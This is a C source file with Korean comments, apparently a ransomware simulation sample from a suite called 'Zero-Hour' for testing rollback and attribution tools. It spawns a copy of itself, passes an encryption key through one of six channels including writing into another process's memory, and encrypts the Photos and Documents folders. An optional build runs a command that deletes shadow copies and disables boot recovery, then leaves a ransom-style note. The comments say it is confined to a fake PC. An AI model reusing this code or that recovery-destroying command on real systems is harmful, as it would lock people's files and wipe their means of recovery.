// 견본 5: 혼자 다 하지 않고 다른 프로그램에 일을 나눠 맡긴다. 자기 자신을 한 번 더 켜서 열쇠를 건네고, 건네받은 쪽이 파일을 잠근다.
// 되감기와 범인 찾기가 프로그램 사이를 건너갈 수 있는지 보려는 것이다. 가짜 PC 밖에서는 움직이지 않는다(guard.h).
//   -DROUTE=1..6  열쇠를 건네는 길: 명령줄 · 통로 · 파일 · 레지스트리 · 함께 보는 메모리 · 남의 메모리에 직접 쓰기
//   -DSTORY       명령 프롬프트와 메모장까지 쓰는 화면용 견본
#define PART
#include "locker.c"
#include <shellapi.h>
#ifndef ROUTE
#define ROUTE 1
#endif
static WCHAR g_me[MAX_PATH], g_line[600];
#define PASS_FILE HOME L"Temp\\pass.dat"
#define PASS_KEY L"Software\\ZeroHourSample"

static void to_hex(WCHAR *o, const u8 *k) { for (int i = 0; i < 32; i++) *o++ = L"0123456789abcdef"[k[i] >> 4], *o++ = L"0123456789abcdef"[k[i] & 15]; *o = 0; }
static u8 digit(WCHAR c) { return c <= '9' ? c - '0' : c - 'a' + 10; }
static void from_hex(u8 *k, const WCHAR *s) { for (int i = 0; i < 32; i++) k[i] = digit(s[2 * i]) << 4 | digit(s[2 * i + 1]); }

/** 자기 자신을 다시 켠다 */
static HANDLE again(const WCHAR *args, DWORD how, HANDLE in, HANDLE *thread) {
  STARTUPINFOW s = {sizeof s};
  PROCESS_INFORMATION p;
  if (in) s.dwFlags = STARTF_USESTDHANDLES, s.hStdInput = in;
  wsprintfW(g_line, L"\"%s\" %s", g_me, args);
  if (!CreateProcessW(g_me, g_line, 0, 0, TRUE, how, 0, 0, &s, &p)) ExitProcess(2);
  if (thread) *thread = p.hThread; else CloseHandle(p.hThread);
  return p.hProcess;
}
/** 열쇠를 건네며 도우미를 켠다 */
__attribute__((noinline)) HANDLE hand_over(void) {
  DWORD n;
#if ROUTE == 1
  WCHAR a[100] = L"/work ";
  to_hex(a + 6, g_key);
  return again(a, 0, 0, 0);
#elif ROUTE == 2
  HANDLE r, w;
  SECURITY_ATTRIBUTES s = {sizeof s, 0, TRUE};
  CreatePipe(&r, &w, &s, 0);
  SetHandleInformation(w, HANDLE_FLAG_INHERIT, 0);
  HANDLE p = again(L"/work", 0, r, 0);
  WriteFile(w, g_key, 32, &n, 0);
  CloseHandle(w);
  return p;
#elif ROUTE == 3
  HANDLE f = CreateFileW(PASS_FILE, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
  WriteFile(f, g_key, 32, &n, 0);
  CloseHandle(f);
  return again(L"/work", 0, 0, 0);
#elif ROUTE == 4
  HKEY k;
  RegCreateKeyExW(HKEY_CURRENT_USER, PASS_KEY, 0, 0, 0, KEY_ALL_ACCESS, 0, &k, 0);
  RegSetValueExW(k, L"pass", 0, REG_BINARY, g_key, 32);
  RegCloseKey(k);
  return again(L"/work", 0, 0, 0);
#elif ROUTE == 5
  HANDLE m = CreateFileMappingW(INVALID_HANDLE_VALUE, 0, PAGE_READWRITE, 0, 4096, L"zero-hour-pass");
  CopyMemory(MapViewOfFile(m, FILE_MAP_WRITE, 0, 0, 0), g_key, 32);
  return again(L"/work", 0, 0, 0);
#else
  HANDLE t, p = again(L"/work", CREATE_SUSPENDED, 0, &t);
  WriteProcessMemory(p, g_key, g_key, 32, 0);
  ResumeThread(t);
  return p;
#endif
}
/** 도우미 쪽: 건네받은 열쇠를 꺼낸다 */
__attribute__((noinline)) void receive(const WCHAR *args) {
  DWORD n = 32;
#if ROUTE == 1
  from_hex(g_key, args);
#elif ROUTE == 2
  ReadFile(GetStdHandle(STD_INPUT_HANDLE), g_key, 32, &n, 0);
#elif ROUTE == 3
  HANDLE f = CreateFileW(PASS_FILE, GENERIC_READ, 0, 0, OPEN_EXISTING, 0, 0);
  ReadFile(f, g_key, 32, &n, 0);
  CloseHandle(f);
  DeleteFileW(PASS_FILE);
#elif ROUTE == 4
  HKEY k;
  RegOpenKeyExW(HKEY_CURRENT_USER, PASS_KEY, 0, KEY_ALL_ACCESS, &k);
  RegQueryValueExW(k, L"pass", 0, 0, g_key, &n);
  RegDeleteValueW(k, L"pass");
  RegCloseKey(k);
#elif ROUTE == 5
  CopyMemory(g_key, MapViewOfFile(OpenFileMappingW(FILE_MAP_READ, FALSE, L"zero-hour-pass"), FILE_MAP_READ, 0, 0, 0), 32);
#endif
}

int WINAPI WinMain(HINSTANCE a, HINSTANCE b, LPSTR c, int d) {
  need_fake_pc();
  GetModuleFileNameW(0, g_me, MAX_PATH);
  WCHAR *l = GetCommandLineW(), *w = 0;
  for (; *l; l++) if (l[0] == '/' && l[1] == 'w' && l[2] == 'o') w = l + 5;
  if (w) {
    receive(w + (*w == ' '));
    Sleep(300);
    lock_folder(HOME L"Photos\\");
    lock_folder(HOME L"Documents\\");
    return 0;
  }
  Sleep(800);
  make_key();
  HANDLE h = hand_over();
#ifdef STORY
  // 복구에 쓰는 사본을 지우라고 시키고, 쪽지를 남겨 메모장으로 띄운다. 가짜 PC의 명령들은 시늉만 한다.
  Sleep(600);
  WCHAR cmd[] = L"cmd.exe /c vssadmin delete shadows /all /quiet & bcdedit /set {default} recoveryenabled no";
  STARTUPINFOW s = {sizeof s};
  PROCESS_INFORMATION p;
  if (CreateProcessW(0, cmd, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &s, &p)) WaitForSingleObject(p.hProcess, INFINITE);
#endif
  WaitForSingleObject(h, INFINITE);
#ifdef STORY
  static const char note[] = "\xef\xbb\xbf당신의 사진과 문서를 잠갔습니다.\r\n\r\n(Zero-Hour 연습용 견본입니다. 돈을 요구하지 않습니다.\r\n시간을 되감아 누가 잠갔는지 찾아보세요.)\r\n";
  HANDLE f = CreateFileW(HOME L"Desktop\\읽어보세요.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
  DWORD n;
  WriteFile(f, note, sizeof note - 1, &n, 0);
  CloseHandle(f);
  ShellExecuteW(0, L"open", HOME L"Desktop\\읽어보세요.txt", 0, 0, SW_SHOW);
#endif
  return 0;
}
